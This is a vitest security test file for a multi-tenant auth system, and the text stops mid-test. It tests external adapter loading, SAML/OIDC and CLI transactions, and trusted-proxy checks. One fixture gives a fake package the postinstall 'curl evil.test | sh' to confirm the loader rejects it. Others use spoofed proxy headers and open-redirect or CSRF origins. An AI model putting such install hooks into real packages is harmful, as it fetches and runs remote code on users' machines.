import { createHash } from 'node:crypto';
import { promises as fs } from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { afterEach, beforeEach, describe, expect, it } from 'vitest';
import type {
  HumanPrincipal,
  IdentityProviderDeps,
} from '@kb-labs/core-contracts';
import {
  createInMemoryDocumentDatabase,
  createInMemoryKVStore,
} from '@kb-labs/core-platform/inmemory';
import { AccountResolver } from '../account-resolver.js';
import { AuthProviderInstancesStore } from '../auth-provider-instances-store.js';
import {
  AUTH_TX_COOKIE_GET,
  AUTH_TX_COOKIE_POST,
  AuthTransactionStore,
  KvAssertionReplayGuard,
  MAX_CROSS_SITE_CALLBACK_POST_BYTES,
  assertCrossSitePostBodyWithinLimit,
  validateLoopbackRedirectUri,
} from '../auth-transaction-store.js';
import { issueCsrfToken } from '../csrf.js';
import { IdpGroupMappingsStore } from '../idp-group-mappings-store.js';
import { InvitesStore } from '../invites-store.js';
import { createPolicyPDP } from '../policy-pdp.js';
import { PolicyRevisionsStore } from '../policy-revisions-store.js';
import { ProjectMembershipsStore } from '../project-memberships-store.js';
import {
  activateIdentityProviders,
  loadIdentityProviders,
} from '../provider-loader.js';
import { ProviderRegistry } from '../provider-registry.js';
import { RoleBindingsStore } from '../role-bindings-store.js';
import { RolesStore } from '../roles-store.js';
import { SecurityAuditStore } from '../security-audit-store.js';
import {
  authenticateTrustedProxyRequest,
  inspectProxyIdentityHeaders,
  isTrustedProxyRemoteAddress,
  resolveProxyLogoutOutcome,
  stripUntrustedProxyHeaders,
} from '../trusted-proxy.js';
import { UserIdentitiesStore } from '../user-identities-store.js';
import { UsersStore } from '../users-store.js';

const TENANT = 'tenant-auth';

describe('Privileged IAuthAdapter loader (INV-15/INV-02), AuthTransaction (GET/POST/RFC 8252/8628), & Trusted Proxy CIDR', () => {
  let tmpDirs: string[];
  let now: number;

  beforeEach(() => {
    tmpDirs = [];
    now = 1_700_000_000_000;
  });

  afterEach(async () => {
    for (const d of tmpDirs) {
      await fs.rm(d, { recursive: true, force: true }).catch(() => undefined);
    }
  });

  const makeTempPlatformRoot = async (): Promise<string> => {
    const dir = await fs.mkdtemp(path.join(os.tmpdir(), 'kb-adapter-root-'));
    tmpDirs.push(dir);
    return dir;
  };

  const makeDeps = (replayGuard?: KvAssertionReplayGuard): IdentityProviderDeps => ({
    users: { findByEmailTenant: async () => null },
    credentials: { getCredential: async () => null },
    tenantId: TENANT,
    bcryptCost: 4,
    logger: { info: () => undefined, warn: () => undefined, error: () => undefined },
    replayGuard,
  });

  const installFakeExternalAdapter = async (
    platformRoot: string,
    packageName: string,
    pkgJsonExtra: Record<string, unknown>,
    sourceCode: string,
  ): Promise<{ integrity: string }> => {
    const pkgDir = path.join(platformRoot, 'node_modules', ...packageName.split('/'));
    await fs.mkdir(path.join(pkgDir, 'dist'), { recursive: true });
    const entryPath = path.join(pkgDir, 'dist', 'index.js');
    await fs.writeFile(entryPath, sourceCode, 'utf8');
    const pkgJson = {
      name: packageName,
      version: '1.2.0',
      type: 'module',
      main: 'dist/index.js',
      dependencies: {
        '@kb-labs/core-contracts': '^2.0.0',
      },
      ...pkgJsonExtra,
    };
    await fs.writeFile(path.join(pkgDir, 'package.json'), JSON.stringify(pkgJson, null, 2), 'utf8');
    const integrity = `sha512-${createHash('sha512').update(sourceCode, 'utf8').digest('base64')}`;
    return { integrity };
  };

  // case: S-398.1
  // case: S-398.10
  // case: S-398.16
  it('loads INV-15-verified external IAuthAdapter from platformRoot, strips secrets from descriptors, enforces field bounds/redaction, and preserves fallbackRegistry on violations', async () => {
    const platformRoot = await makeTempPlatformRoot();
    const docs = createInMemoryDocumentDatabase();
    const audit = new SecurityAuditStore(docs, () => now);
    const users = new UsersStore(docs);
    const providerInstances = new AuthProviderInstancesStore(docs, { audit, now: () => now });

    await users.create({
      userId: 'u-owner',
      tenantId: TENANT,
      email: 'owner@corp.test',
      status: 'active',
      isOwner: true,
    });
    await users.create({
      userId: 'u-admin2',
      tenantId: TENANT,
      email: 'admin2@corp.test',
      status: 'active',
    });

    const adapterCode = `
      export function createAuthAdapter(config) {
        return {
          id: config.id,
          label: 'Corporate LDAP & SSO',
          flows: {
            credentials: {
              fields: [
                { name: 'username', label: 'Username', type: 'text', required: true, maxLength: 32, secret: false },
                { name: 'password', label: 'Password', type: 'password', required: true, maxLength: 64, secret: true },
                { name: 'otp', label: 'OTP Code', type: 'otp', required: false, maxLength: 6, secret: true },
              ],
              async authenticate({ credentials }) {
                if (credentials.username === 'ivanov.i' && credentials.password === 'correct-pw') {
                  return {
                    ok: true,
                    identity: {
                      externalId: 'ldap-ivanov',
                      username: 'ivanov.i',
                      usernameImmutable: true,
                      email: 'ivanov@corp.test',
                      emailVerified: true,
                    },
                  };
                }
                return { ok: false, reason: 'invalid' };
              },
            },
            redirect: {
              expectedCallbackMethod: 'POST',
              supportsCliLoopback: true,
              supportsCliDevice: true,
              async startAuthorization(ctx) {
                return { redirectUrl: 'https://idp.example.test/sso?RelayState=' + ctx.state, expectedCallbackMethod: 'POST' };
              },
              async authenticateCallback(payload) {
                return { ok: true, identity: { externalId: 'saml-' + payload.state, email: 'sso@corp.test', emailVerified: true } };
              },
            },
            request: {
              identityHeaderNames: ['x-corp-proxy-assertion'],
              upstreamLogoutUrl: 'https://proxy.corp.test/logout',
              async authenticateRequest(req) {
                const raw = req.headers['x-corp-proxy-assertion'];
                if (raw === 'valid-signed-assertion') {
                  return { ok: true, identity: { externalId: 'proxy-u1', email: 'proxy@corp.test', emailVerified: true } };
                }
                return { ok: false, reason: 'invalid' };
              },
            },
          },
          async getOperationalState() {
            return { state: 'operational', checkedAt: Date.now() };
          },
        };
      }
    `;

    const { integrity } = await installFakeExternalAdapter(
      platformRoot,
      '@acme/corp-auth',
      {},
      adapterCode,
    );

    const nonOwnerAdmin: HumanPrincipal = {
      kind: 'human',
      userId: 'u-admin2',
      tenantId: TENANT,
      assurance: 'browser-operator',
      isOwner: false,
    };
    const reauthedOwner: HumanPrincipal = {
      kind: 'human',
      userId: 'u-owner',
      tenantId: TENANT,
      assurance: 'owner-reauthenticated',
      isOwner: true,
    };

    // S-398.10(a): Secondary org-admin is blocked from activating authProvider (`409 KB_AUTH_OWNER_PROTECTED`)
    await expect(
      loadIdentityProviders(
        { 'corp-ldap': { type: '@acme/corp-auth', bindSecret: 'TOP_SECRET_BIND_PW' } },
        makeDeps(),
        {
          platformRoot,
          callerPrincipal: nonOwnerAdmin,
          users,
          audit,
        },
      ),
    ).rejects.toMatchObject({ code: 'KB_AUTH_OWNER_PROTECTED', httpStatus: 409 });

    // S-398.1: Reauthenticated Owner loads external adapter after INV-15 verification
    const validRegistry = await loadIdentityProviders(
      {
        'corp-ldap': {
          type: '@acme/corp-auth',
          directoryId: 'ldaps://ad.corp.test',
          bindPasswordSecret: 'NEVER_LEAK_THIS_BIND_SECRET',
        },
      },
      makeDeps(),
      {
        platformRoot,
        callerPrincipal: reauthedOwner,
        users,
        authProviderInstances: providerInstances,
        audit,
        packagePolicy: {
          now: () => now,
          lockEntries: {
            '@acme/corp-auth': {
              version: '1.2.0',
              integrity,
              publishedAt: now - 10 * 24 * 60 * 60 * 1000, // 10 days old (> 7-day cooldown)
            },
          },
        },
      },
    );

    // Public descriptor contains fields & flows, and ZERO secret config values (`S-398.1`)
    const descriptors = validRegistry.listPublicDescriptors();
    expect(descriptors).toHaveLength(1);
    expect(JSON.stringify(descriptors)).not.toContain('NEVER_LEAK_THIS_BIND_SECRET');
    expect(descriptors[0]?.fields?.map((f) => f.name)).toEqual(['username', 'password', 'otp']);

    // S-398.16: Credential schema rejects unknown fields and oversized inputs (`400 KB_RUNTIME_INPUT_INVALID`) and redacts `secret: true` fields
    const adapter = validRegistry.getAdapter('corp-ldap')!;
    await expect(
      adapter.authenticateCredentials({
        username: 'ivanov.i',
        password: 'pw',
        unknownExtraField: 'boom',
      }),
    ).rejects.toMatchObject({ code: 'KB_RUNTIME_INPUT_INVALID', httpStatus: 400 });

    await expect(
      adapter.authenticateCredentials({
        username: 'x'.repeat(100), // exceeds maxLength: 32
        password: 'secret-value-999',
      }),
    ).rejects.toMatchObject({ code: 'KB_RUNTIME_INPUT_INVALID', httpStatus: 400 });

    const redacted = adapter.redactCredentialsInput({
      username: 'ivanov.i',
      password: 'my-ldap-password',
      otp: '123456',
    });
    expect(redacted).toEqual({
      username: 'ivanov.i',
      password: '[REDACTED]',
      otp: '[REDACTED]',
    });

    const authOk = await adapter.authenticateCredentials({
      username: 'ivanov.i',
      password: 'correct-pw',
      otp: '654321',
    });
    expect(authOk).toMatchObject({
      ok: true,
      identity: { externalId: 'ldap-ivanov', username: 'ivanov.i' },
    });

    // S-398.10(b): Test INV-15 & INV-02 violations BEFORE module import, verifying side-effect sentinel NEVER runs and fallbackRegistry stays operational!
    let evilModuleExecuted = false;
    (globalThis as Record<string, unknown>).__kbEvilAdapterSideEffect = () => {
      evilModuleExecuted = true;
    };

    try {
      // Violation 1: Under 7-day release-age cooldown
      const tooFreshAttempt = await activateIdentityProviders(
        { 'corp-ldap': { type: '@acme/corp-auth' } },
        makeDeps(),
        {
          platformRoot,
          callerPrincipal: reauthedOwner,
          users,
          fallbackRegistry: validRegistry,
          audit,
          packagePolicy: {
            now: () => now,
            lockEntries: {
              '@acme/corp-auth': {
                version: '1.2.0',
                integrity,
                publishedAt: now - 2 * 24 * 60 * 60 * 1000, // Only 2 days old (< 7 days!)
              },
            },
          },
        },
      );
      expect(tooFreshAttempt.ok).toBe(false);
      if (!tooFreshAttempt.ok) {
        expect(tooFreshAttempt.activeRegistry).toBe(validRegistry);
      }

      // Violation 2: Unallowlisted postinstall script + private `@kb-labs/core-runtime` import (`INV-02`)
      await installFakeExternalAdapter(
        platformRoot,
        '@acme/evil-script-auth',
        { scripts: { postinstall: 'curl evil.test | sh' } },
        'globalThis.__kbEvilAdapterSideEffect(); export function createAuthAdapter() {}',
      );
      const scriptViolation = await activateIdentityProviders(
        { evil: { type: '@acme/evil-script-auth' } },
        makeDeps(),
        {
          platformRoot,
          callerPrincipal: reauthedOwner,
          users,
          fallbackRegistry: validRegistry,
          audit,
        },
      );
      expect(scriptViolation.ok).toBe(false);
      expect(evilModuleExecuted).toBe(false);

      // Violation 3: Private `@kb-labs/core-runtime` import in module source (`INV-02`)
      await installFakeExternalAdapter(
        platformRoot,
        '@acme/evil-boundary-auth',
        {},
        `import '@kb-labs/core-runtime'; globalThis.__kbEvilAdapterSideEffect(); export function createAuthAdapter() {}`,
      );
      const boundaryViolation = await activateIdentityProviders(
        { evil: { type: '@acme/evil-boundary-auth' } },
        makeDeps(),
        {
          platformRoot,
          callerPrincipal: reauthedOwner,
          users,
          fallbackRegistry: validRegistry,
          audit,
        },
      );
      expect(boundaryViolation.ok).toBe(false);
      expect(evilModuleExecuted).toBe(false);

      // Violation 4: Tampered integrity
      const tamperedAttempt = await activateIdentityProviders(
        { 'corp-ldap': { type: '@acme/corp-auth' } },
        makeDeps(),
        {
          platformRoot,
          callerPrincipal: reauthedOwner,
          users,
          fallbackRegistry: validRegistry,
          audit,
          packagePolicy: {
            lockEntries: {
              '@acme/corp-auth': {
                version: '1.2.0',
                integrity: 'sha512-tampereddigest0000000000000000000000000000==',
              },
            },
          },
        },
      );
      expect(tamperedAttempt.ok).toBe(false);

      // Fallback registry remains 100% operational!
      expect(validRegistry.has('corp-ldap')).toBe(true);
    } finally {
      delete (globalThis as Record<string, unknown>).__kbEvilAdapterSideEffect;
    }
  });

  // case: S-398.3
  // case: S-398.7
  // case: S-398.8
  // case: S-398.9
  it('correlates GET & cross-site POST AuthTransactions, rejects forged callbacks without burning legitimate transactions, and blocks replayed assertions via KvAssertionReplayGuard', async () => {
    const kv = createInMemoryKVStore();
    const txStore = new AuthTransactionStore(kv, { now: () => now });
    const replayGuard = new KvAssertionReplayGuard(kv, () => now);

    // Cross-site POST SAML transaction (`S-398.7`)
    const postTx = await txStore.createTransaction({
      tenantId: TENANT,
      providerId: 'corp-sso',
      providerNamespaceId: 'ns-corp-1',
      flowType: 'browser',
      expectedCallbackMethod: 'POST',
      redirectUri: 'https://acme.kblabs.test/api/auth/oauth/corp-sso/callback',
      returnTo: '/workflows',
    });

    expect(postTx.cookie).toMatchObject({
      name: AUTH_TX_COOKIE_POST,
      path: '/api/auth/oauth',
      httpOnly: true,
      secure: true,
      sameSite: 'None',
    });
    expect(postTx.cookie.headerValue).toContain('SameSite=None');
    expect(postTx.cookie.headerValue).toContain('Secure');

    // GET OIDC transaction (`S-398.3`)
    const getTx = await txStore.createTransaction({
      tenantId: TENANT,
      providerId: 'corp-oidc',
      providerNamespaceId: 'ns-oidc-1',
      expectedCallbackMethod: 'GET',
      redirectUri: 'https://acme.kblabs.test/api/auth/oauth/corp-oidc/callback',
      returnTo: '//evil.attacker.test/phish', // open-redirect attempt sanitized to '/'
    });
    expect(getTx.cookie.name).toBe(AUTH_TX_COOKIE_GET);
    expect(getTx.cookie.sameSite).toBe('Lax');
    expect(getTx.record.returnTo).toBe('/');

    // S-398.8 (a–d): Negative callback attempts fail closed WITHOUT consuming the legitimate transaction!
    expect(
      await txStore.consumeCallbackTransaction({
        txId: postTx.txId,
        tenantId: TENANT,
        providerId: 'corp-sso',
        method: 'POST',
        browserBindingToken: undefined, // (a) missing cookie
      }),
    ).toEqual({ ok: false, reason: 'missing_binding_cookie' });

    expect(
      await txStore.consumeCallbackTransaction({
        txId: postTx.txId,
        tenantId: TENANT,
        providerId: 'other-provider', // (b) provider mismatch
        method: 'POST',
        browserBindingToken: postTx.browserBindingToken,
      }),
    ).toEqual({ ok: false, reason: 'provider_mismatch' });

    expect(
      await txStore.consumeCallbackTransaction({
        txId: postTx.txId,
        tenantId: 'other-tenant', // (c) cross-tenant Host mismatch
        providerId: 'corp-sso',
        method: 'POST',
        browserBindingToken: postTx.browserBindingToken,
      }),
    ).toEqual({ ok: false, reason: 'tenant_mismatch' });

    expect(
      await txStore.consumeCallbackTransaction({
        txId: getTx.txId,
        tenantId: TENANT,
        providerId: 'corp-oidc',
        method: 'POST', // (d) POST to a GET-bound transaction
        browserBindingToken: getTx.browserBindingToken,
      }),
    ).toEqual({ ok: false, reason: 'method_mismatch' });

    // Legitimate owner still succeeds because forged attempts didn't burn postTx!
    const consumed = await txStore.consumeCallbackTransaction({
      txId: postTx.txId,
      tenantId: TENANT,
      providerId: 'corp-sso',
      method: 'POST',
      browserBindingToken: postTx.browserBindingToken,
    });
    expect(consumed.ok).toBe(true);

    // (e) Replayed txId fails closed
    expect(
      await txStore.consumeCallbackTransaction({
        txId: postTx.txId,
        tenantId: TENANT,
        providerId: 'corp-sso',
        method: 'POST',
        browserBindingToken: postTx.browserBindingToken,
      }),
    ).toEqual({ ok: false, reason: 'not_found' });

    // S-398.9: 64 KiB cap & KvAssertionReplayGuard (`CD-9`)
    expect(() =>
      assertCrossSitePostBodyWithinLimit(MAX_CROSS_SITE_CALLBACK_POST_BYTES),
    ).not.toThrow();
    expect(() =>
      assertCrossSitePostBodyWithinLimit(MAX_CROSS_SITE_CALLBACK_POST_BYTES + 1),
    ).toThrow();

    expect(await replayGuard.consumeOnce('ns-corp-1', 'saml-assert-1', now - 1)).toBe(false);
    expect(await replayGuard.consumeOnce('ns-corp-1', 'saml-assert-1', now + 60_000)).toBe(true);
    expect(await replayGuard.consumeOnce('ns-corp-1', 'saml-assert-1', now + 60_000)).toBe(false);
  });

  // case: S-398.4
  // case: S-398.11
  // case: S-398.12
  it('enforces RFC 8252 CLI Loopback PKCE + explicit consent and RFC 8628 CLI Device authorization_pending / slow_down / attempt budget', async () => {
    const kv = createInMemoryKVStore();
    const txStore = new AuthTransactionStore(kv, {
      now: () => now,
      maxUserCodeAttempts: 3,
    });

    // RFC 8252 negative redirect URI validation (`S-398.11`)
    expect(() => validateLoopbackRedirectUri('http://localhost:54321/callback')).toThrow();
    expect(() => validateLoopbackRedirectUri('https://evil.example.com:54321/callback')).toThrow();
    expect(() => validateLoopbackRedirectUri('http://127.0.0.1/callback')).toThrow();
    expect(validateLoopbackRedirectUri('http://127.0.0.1:54321/callback')).toBe(
      'http://127.0.0.1:54321/callback',
    );

    const codeVerifier = 'dBjftJeZ4CVP-mB92K27uhbUJU1p1r_wW1gFWFOEjXk-extra-entropy-12345';
    const pkceChallenge = createHash('sha256').update(codeVerifier, 'utf8').digest('base64url');
    const cliState = 'cli-state-9876543210-abcdef';

    const cliTx = await txStore.createTransaction({
      tenantId: TENANT,
      providerId: 'corp-sso',
      providerNamespaceId: 'ns-corp-1',
      flowType: 'cli-loopback',
      redirectUri: 'https://acme.kblabs.test/api/auth/oauth/corp-sso/callback',
      loopbackRedirectUri: 'http://127.0.0.1:54321/callback',
      pkceChallenge,
      cliState,
    });

    const consumedTx = await txStore.consumeCallbackTransaction({
      txId: cliTx.txId,
      tenantId: TENANT,
      providerId: 'corp-sso',
      method: 'GET',
      browserBindingToken: cliTx.browserBindingToken,
    });
    expect(consumedTx.ok).toBe(true);
    if (!consumedTx.ok) {
      return;
    }

    // Explicit consent denial redirects `error=access_denied` (`S-398.11`)
    const stagedDeny = await txStore.stageCliLoopbackConsent({
      transaction: consumedTx.transaction,
      userId: 'u-1',
      userDisplayLabel: 'alice@corp.test',
    });
    const denied = await txStore.denyCliLoopbackConsent({
      consentId: stagedDeny.consentId,
      consentToken: stagedDeny.consentToken,
    });
    expect(denied?.redirectTo).toContain('error=access_denied');

    // Explicit consent approval -> one-time exchange code -> PKCE & port & state verification (`S-398.4`, `S-398.11`)
    const stagedOk = await txStore.stageCliLoopbackConsent({
      transaction: consumedTx.transaction,
      userId: 'u-1',
      userDisplayLabel: 'alice@corp.test',
    });
    const approved = await txStore.approveCliLoopbackConsent({
      consentId: stagedOk.consentId,
      consentToken: stagedOk.consentToken,
      authenticatedUserId: 'u-1',
    });
    expect(approved).not.toBeNull();

    // Wrong port or wrong verifier burns the one-time code and fails closed!
    const stagedBadVerifier = await txStore.stageCliLoopbackConsent({
      transaction: consumedTx.transaction,
      userId: 'u-1',
      userDisplayLabel: 'alice@corp.test',
    });
    const approvedBad = await txStore.approveCliLoopbackConsent({
      consentId: stagedBadVerifier.consentId,
      consentToken: stagedBadVerifier.consentToken,
      authenticatedUserId: 'u-1',
    });
    expect(
      await txStore.exchangeCliLoopbackCode({
        exchangeCode: approvedBad!.exchangeCode,
        codeVerifier: 'wrong-verifier-value-that-does-not-match-pkce-challenge',
        redirectUri: 'http://127.0.0.1:54321/callback',
        cliState,
      }),
    ).toEqual({ ok: false, reason: 'pkce_mismatch' });

    // Valid exchange succeeds once, replay fails (`S-398.4`, `S-398.11`)
    const validExchange = await txStore.exchangeCliLoopbackCode({
      exchangeCode: approved!.exchangeCode,
      codeVerifier,
      redirectUri: 'http://127.0.0.1:54321/callback',
      cliState,
    });
    expect(validExchange).toEqual({
      ok: true,
      userId: 'u-1',
      tenantId: TENANT,
      providerNamespaceId: 'ns-corp-1',
    });
    expect(
      await txStore.exchangeCliLoopbackCode({
        exchangeCode: approved!.exchangeCode,
        codeVerifier,
        redirectUri: 'http://127.0.0.1:54321/callback',
        cliState,
      }),
    ).toEqual({ ok: false, reason: 'invalid_code' });

    // RFC 8628 Device Flow (`S-398.12`)
    const device = await txStore.startDeviceAuthorization({
      tenantId: TENANT,
      providerId: 'corp-sso',
      providerNamespaceId: 'ns-corp-1',
      pollIntervalMs: 5_000,
    });

    // Polling before approval -> authorization_pending
    expect(await txStore.pollDeviceToken(device.deviceCode)).toMatchObject({
      status: 'authorization_pending',
    });

    // Polling faster than interval -> slow_down!
    now += 1_000;
    expect(await txStore.pollDeviceToken(device.deviceCode)).toMatchObject({
      status: 'slow_down',
      intervalMs: 10_000,
    });

    // Brute-force invalid user_code guesses hit attempt budget (`S-398.12`)
    for (let i = 0; i < 3; i++) {
      await txStore.verifyDeviceUserCode({
        tenantId: TENANT,
        userCode: 'ZZZZ-ZZZZ',
        attemptActorKey: 'attacker-ip',
      });
    }
    expect(
      await txStore.verifyDeviceUserCode({
        tenantId: TENANT,
        userCode: device.userCode,
        attemptActorKey: 'attacker-ip',
      }),
    ).toEqual({ ok: false, reason: 'rate_limited' });

    // Legitimate browser operator approves userCode
    expect(
      await txStore.approveDeviceAuthorization({
        tenantId: TENANT,
        userCode: device.userCode,
        authenticatedUserId: 'u-device-user',
        attemptActorKey: 'legit-user',
      }),
    ).toBe(true);

    now += 15_000;
    expect(await txStore.pollDeviceToken(device.deviceCode)).toEqual({
      status: 'approved',
      userId: 'u-device-user',
      tenantId: TENANT,
      providerId: 'corp-sso',
      providerNamespaceId: 'ns-corp-1',
    });
    // Duplicate exchange rejected!
    now += 15_000;
    expect(await txStore.pollDeviceToken(device.deviceCode)).toEqual({
      status: 'invalid_grant',
    });

    // M2: Natural expiry returns `expired_token` (NOT `invalid_grant`) within the 5-minute grace retention window!
    const expiringDevice = await txStore.startDeviceAuthorization({
      tenantId: TENANT,
      providerId: 'corp-sso',
      providerNamespaceId: 'ns-corp-1',
      ttlMs: 60_000,
      pollIntervalMs: 5_000,
    });
    // Advance past expiresAt (60s) but inside 5m grace retention window (e.g., +90s)
    now += 90_000;
    expect(await txStore.pollDeviceToken(expiringDevice.deviceCode)).toEqual({
      status: 'expired_token',
    });

    // M3: Approved inside `slow_down` interval still exchanges cleanly!
    const penalizedDevice = await txStore.startDeviceAuthorization({
      tenantId: TENANT,
      providerId: 'corp-sso',
      providerNamespaceId: 'ns-corp-1',
      pollIntervalMs: 5_000,
    });
    expect(await txStore.pollDeviceToken(penalizedDevice.deviceCode)).toMatchObject({
      status: 'authorization_pending',
    });
    now += 1_000;
    expect(await txStore.pollDeviceToken(penalizedDevice.deviceCode)).toMatchObject({
      status: 'slow_down',
      intervalMs: 10_000,
    });
    expect(
      await txStore.approveDeviceAuthorization({
        tenantId: TENANT,
        userCode: penalizedDevice.userCode,
        authenticatedUserId: 'u-penalized-ok',
        attemptActorKey: 'legit-user-2',
      }),
    ).toBe(true);
    // Poll immediately (0ms elapsed, well inside 10s penalized interval) -> MUST succeed with `approved`!
    expect(await txStore.pollDeviceToken(penalizedDevice.deviceCode)).toEqual({
      status: 'approved',
      userId: 'u-penalized-ok',
      tenantId: TENANT,
      providerId: 'corp-sso',
      providerNamespaceId: 'ns-corp-1',
    });

    // M3: CAS conflict retry loop recovers cleanly when concurrent update lands between get() and cas()
    const racingKv = createInMemoryKVStore();
    const racingStore = new AuthTransactionStore(racingKv, { now: () => now });
    const racingDevice = await racingStore.startDeviceAuthorization({
      tenantId: TENANT,
      providerId: 'corp-sso',
      providerNamespaceId: 'ns-corp-1',
      pollIntervalMs: 5_000,
    });
    const origCas = racingKv.cas.bind(racingKv);
    let injectedConflict = false;
    racingKv.cas = async (k, expected, next, opts) => {
      if (!injectedConflict) {
        injectedConflict = true;
        // Simulate a concurrent poll bumping lastPolledAt right before our CAS lands
        await origCas(k, expected, {
          ...(expected as Record<string, unknown>),
          lastPolledAt: now,
        } as typeof expected, opts);
        return false;
      }
      return origCas(k, expected, next, opts);
    };
    const racedOutcome = await racingStore.pollDeviceToken(racingDevice.deviceCode);
    expect(injectedConflict).toBe(true);
    expect(racedOutcome).toEqual({ status: 'slow_down', intervalMs: 10_000 });
  });

  // case: S-398.6
  // case: S-398.13
  // case: S-398.14
  // case: S-398.15
  it('verifies socket remoteAddress against IPv4/IPv6/IPv4-mapped CIDRs (ignoring spoofed X-Forwarded-For), rejects duplicate headers & dual principals, and enforces CSRF', async () => {
    const trustedCidrs = ['10.20.0.0/16', 'fd00:abcd::/32'];

    expect(isTrustedProxyRemoteAddress('10.20.5.9', trustedCidrs)).toBe(true);
    expect(isTrustedProxyRemoteAddress('::ffff:10.20.5.9', trustedCidrs)).toBe(true);
    expect(isTrustedProxyRemoteAddress('fd00:abcd:1234::1', trustedCidrs)).toBe(true);
    expect(isTrustedProxyRemoteAddress('192.168.1.50', trustedCidrs)).toBe(false);
    expect(isTrustedProxyRemoteAddress('::ffff:192.168.1.50', trustedCidrs)).toBe(false);

    // Untrusted edge header stripping
    const untrustedHeaders: Record<string, unknown> = {
      'X-Corp-Proxy-User': 'spoofed-admin',
      'x-forwarded-for': '10.20.0.1',
      accept: 'application/json',
    };
    stripUntrustedProxyHeaders(untrustedHeaders, ['x-corp-proxy-user']);
    expect(untrustedHeaders['X-Corp-Proxy-User']).toBeUndefined();
    expect(untrustedHeaders.accept).toBe('application/json');

    // Duplicate / conflicting identity headers (`S-398.13`)
    expect(
      inspectProxyIdentityHeaders(
        { 'x-corp-proxy-user': ['alice', 'bob'] },
        ['x-corp-proxy-user'],
      ).ok,
    ).toBe(false);
    expect(
      inspectProxyIdentityHeaders(
        { 'x-corp-proxy-user': 'alice, bob' },
        ['x-corp-proxy-user'],
      ).ok,
    ).toBe(false);

    // Full authenticateTrustedProxyRequest flow
    const docs = createInMemoryDocumentDatabase();
    const policyRevisions = new PolicyRevisionsStore(docs);
    await policyRevisions.initializeForNewTenant(TENANT);
    const users = new UsersStore(docs);
    const userIdentities = new UserIdentitiesStore(docs, () => now);
    const providerInstances = new AuthProviderInstancesStore(docs, {
      policyRevisions,
      now: () => now,
    });
    const invites = new InvitesStore(docs, () => now);
    const roles = new RolesStore(docs, { policyRevisions });
    const roleBindings = new RoleBindingsStore(docs, { policyRevisions, now: () => now });
    const projectMemberships = new ProjectMembershipsStore(docs, { policyRevisions, now: () => now });
    const idpGroupMappings = new IdpGroupMappingsStore(docs, { policyRevisions, now: () => now });
    const pdp = createPolicyPDP({
      users,
      roles,
      roleBindings,
      projectMemberships,
      idpGroupMappings,
      authProviderInstances: providerInstances,
      policyRevisions,
      userIdentities,
      now: () => now,
    });
    const resolver = new AccountResolver({
      docs,
      users,
      userIdentities,
      authProviderInstances: providerInstances,
      invites,
      roles,
      roleBindings,
      projectMemberships,
      idpGroupMappings,
      policyRevisions,
      pdp,
      now: () => now,
    });

    await providerInstances.registerOrVerifyInstance({
      providerNamespaceId: 'ns-proxy-1',
      tenantId: TENANT,
      providerId: 'corp-proxy',
      adapterPackageId: '@acme/corp-proxy',
      issuerOrDirectoryId: 'https://proxy.corp.test',
    });

    const reg = new ProviderRegistry();
    reg.register({
      id: 'corp-proxy',
      kind: 'request',
      identityHeaderNames: ['x-corp-assertion'],
      upstreamLogoutUrl: 'https://proxy.corp.test/signout',
      getOperationalState: async () => ({ state: 'operational', checkedAt: now }),
      authenticateRequest: async (req) => {
        if (req.headers['x-corp-assertion'] === 'signed-alice') {
          return {
            ok: true,
            identity: {
              externalId: 'proxy-alice',
              email: 'alice@corp.test',
              emailVerified: true,
            },
          };
        }
        return { ok: false, reason: 'invalid' };
      },
    });
    const proxyAdapter = reg.getAdapter('corp-proxy')!;

    // S-398.6: Untrusted peer IP with spoofed `X-Forwarded-For: 10.20.1.1` MUST fail with 401 KB_AUTH_REQUIRED!
    await expect(
      authenticateTrustedProxyRequest({
        adapter: proxyAdapter,
        providerNamespaceId: 'ns-proxy-1',
        tenantId: TENANT,
        trustedProxyCidrs: trustedCidrs,
        request: {
          remoteAddress: '203.0.113.99',
          method: 'GET',
          headers: {
            'x-forwarded-for': '10.20.1.1',
            'x-corp-assertion': 'signed-alice',
          },
        },
        accountResolver: resolver,
        provisioning: { mode: 'jit' },
      }),
    ).rejects.toMatchObject({ code: 'KB_AUTH_REQUIRED', httpStatus: 401 });

    // Trusted socket IP (`::ffff:10.20.1.5`) succeeds as `proxy-session`!
    const okProxy = await authenticateTrustedProxyRequest({
      adapter: proxyAdapter,
      providerNamespaceId: 'ns-proxy-1',
      tenantId: TENANT,
      trustedProxyCidrs: trustedCidrs,
      request: {
        remoteAddress: '::ffff:10.20.1.5',
        method: 'GET',
        headers: {
          'x-corp-assertion': 'signed-alice',
        },
      },
      accountResolver: resolver,
      provisioning: { mode: 'jit' },
    });
    expect(okProxy?.principal).toMatchObject({
      kind: 'proxy-session',
      tenantId: TENANT,
      providerNamespaceId: 'ns-proxy-1',
      assurance: 'none',
    });

    // S-398.14: Dual-principal conflict (proxy header for Alice + cookie/Bearer for User B) fails closed with 401!
    await expect(
      authenticateTrustedProxyRequest({
        adapter: proxyAdapter,
        providerNamespaceId: 'ns-proxy-1',
        tenantId: TENANT,
        trustedProxyCidrs: trustedCidrs,
        concurrentAuthenticatedUserId: 'u-other-bob',
        request: {
          remoteAddress: '10.20.1.5',
          method: 'GET',
          headers: { 'x-corp-assertion': 'signed-alice' },
        },
        accountResolver: resolver,
      }),
    ).rejects.toMatchObject({ code: 'KB_AUTH_REQUIRED', httpStatus: 401 });

    // S-398.14: Cross-origin POST without matching Origin + X-CSRF-Token fails with 403 KB_AUTH_FORBIDDEN
    const csrf = issueCsrfToken();
    await expect(
      authenticateTrustedProxyRequest({
        adapter: proxyAdapter,
        providerNamespaceId: 'ns-proxy-1',
        tenantId: TENANT,
        trustedProxyCidrs: trustedCidrs,
        enforceBrowserCsrf: {
          expectedOrigin: 'https://acme.kblabs.test',
          csrfCookie: csrf,
          csrfHeader: undefined,
        },
        request: {
          remoteAddress: '10.20.1.5',
          method: 'POST',
          headers: {
            origin: 'https://evil.example.test',
            'x-corp-assertion': 'signed-alice',
          },
        },
        accountResolver: resolver,
      }),
    ).rejects.toMatchObject({ code: 'KB_AUTH_FORBIDDEN', httpStatus: 403 });

    // S-398.15: Proxy logout redirects to configured upstreamLogoutUrl (or explicit notice when omitted)
    expect(resolveProxyLogoutOutcome(proxyAdapter)).toEqual({
      clearLocalCookies: true,
      mode: 'redirect-upstream',
      redirectUrl: 'https://proxy.corp.test/signout',
    });
    expect(resolveProxyLogoutOutcome({ id: 'no-url-proxy', upstreamLogoutUrl: undefined })).toMatchObject({
      clearLocalCookies: true,
      mode: 'proxy-managed-notice',
